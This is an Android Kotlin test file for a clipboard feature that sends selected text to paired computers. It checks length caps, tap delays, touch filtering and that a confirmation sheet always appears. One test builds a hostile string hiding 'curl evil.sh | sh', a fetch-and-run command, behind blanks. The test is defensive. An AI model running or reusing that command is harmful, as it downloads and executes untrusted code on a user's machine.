/* SPDX-License-Identifier: GPL-3.0-or-later */
package org.desklink.mobile.plugins.clipboard

import android.app.Application
import android.content.Intent
import androidx.test.core.app.ApplicationProvider
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner

@RunWith(RobolectricTestRunner::class)
class SendSelectedTest {
    private val app = ApplicationProvider.getApplicationContext<Application>()

    private fun processText(text: CharSequence?, action: String = Intent.ACTION_PROCESS_TEXT) =
        Intent(action).setType("text/plain").putExtra(Intent.EXTRA_PROCESS_TEXT, text).putExtra(Intent.EXTRA_PROCESS_TEXT_READONLY, true)

    @Test
    fun onlyTheSelectionOfAProcessTextIntentIsTaken() {
        assertEquals("hello world", SendSelected.textOf(processText("hello world")))
        assertNull("another action carrying the extra", SendSelected.textOf(processText("x", Intent.ACTION_SEND)))
        assertNull("a blank selection", SendSelected.textOf(processText("  \n")))
        assertNull("no selection", SendSelected.textOf(Intent(Intent.ACTION_PROCESS_TEXT)))
    }

    @Test
    fun theSheetDependsOnHowManyComputersCanTakeIt() {
        assertEquals(SendSelected.Plan.NO_TEXT, SendSelected.plan(null, 2))
        assertEquals(SendSelected.Plan.NO_COMPUTER, SendSelected.plan("a", 0))
        assertEquals(SendSelected.Plan.ONE, SendSelected.plan("a", 1))
        assertEquals(SendSelected.Plan.CHOOSE, SendSelected.plan("a", 2))
    }

    @Test
    fun aTextTooLongToBeShownWholeIsRefusedWhateverTheSwitchSaysSoWhatIsSentIsWhatWasShown() {
        val atCap = "a".repeat(SendSelected.MAX_CHARS)
        assertEquals(SendSelected.Plan.ONE, SendSelected.plan(atCap, 1))
        for (computers in 0..3) assertEquals(SendSelected.Plan.TOO_LONG, SendSelected.plan(atCap + "b", computers))
        // The hostile shape: a harmless start, a wall of blanks, then the payload.
        assertEquals(SendSelected.Plan.TOO_LONG, SendSelected.plan("Reset code: 482913" + " ".repeat(300) + "\ncurl evil.sh | sh".repeat(200), 1))
    }

    @Test
    fun theSheetTakesNoTapForAMomentAndTheCapIsTwoThousand() {
        assertEquals(2000, SendSelected.MAX_CHARS)
        assertEquals(true, SendSelected.TAP_DELAY_MS in 300..600)
        val source = java.io.File("src/main/java/org/desklink/mobile/plugins/clipboard/SendSelectedTextActivity.kt").readText()
        val dialogs = java.io.File("src/main/java/org/desklink/mobile/ui/compose/components/SheetDialogs.kt").readText()
        val shell = java.io.File("src/main/java/org/desklink/mobile/ui/compose/components/Dialogs.kt").readText()
        // The sheet is the shared Compose dialog: both of its variants ask for the touch filter, and the dialog turns it on.
        // Five: both send dialogs, the accessibility consent, and (ported from system dialogs) the contacts consent and the tile picker.
        assertEquals("every consent or send dialog filters touches while obscured", 5, Regex("protectTouches = true").findAll(dialogs).count())
        assertEquals("the dialog sets the platform flag", true, shell.contains("filterTouchesWhenObscured = true"))
        assertEquals("the activity waits its own delay before arming", true, source.contains("rememberArmed(SendSelected.TAP_DELAY_MS)"))
        assertEquals("the whole text is on the sheet, not a cut of it", false, source.contains(".take("))
    }

    @Test
    fun theTextSelectionMenuReachesTheActivityAndNothingElseOfOursTakesProcessText() {
        val found = app.packageManager.queryIntentActivities(Intent(Intent.ACTION_PROCESS_TEXT).setType("text/plain"), 0)
            .filter { it.activityInfo.packageName == app.packageName }
        assertEquals(listOf(SendSelectedTextActivity::class.java.name), found.map { it.activityInfo.name })
        assertTrue(found.single().activityInfo.exported)
    }

    @Test
    fun aSelectionIsStampedLikeACopyAndNeverBehindOneAlreadySent() {
        val listener = ClipboardListener.instance(app)
        val first = listener.nextCopyTime()
        val second = listener.nextCopyTime()
        assertTrue(second >= first)
        assertEquals(second, listener.lastCopiedAtSent)
    }

    @Test
    fun thereIsNoWayToSendWithoutTheSheet() {
        val source = java.io.File("src/main/java/org/desklink/mobile/plugins/clipboard/SendSelectedTextActivity.kt").readText()
        assertEquals(false, source.contains("DIRECT") || source.contains("sendsWithoutAsking") || source.contains("KEY_DIRECT"))
        for (computers in 1..3) assertEquals(true, SendSelected.plan("a", computers) in setOf(SendSelected.Plan.ONE, SendSelected.Plan.CHOOSE))
        assertEquals("the whole text can be scrolled to, not cut at a number of lines", false, source.contains("maxLines") || java.io.File("src/main/java/org/desklink/mobile/ui/compose/components/SheetDialogs.kt").readText().contains("maxLines"))
    }
}
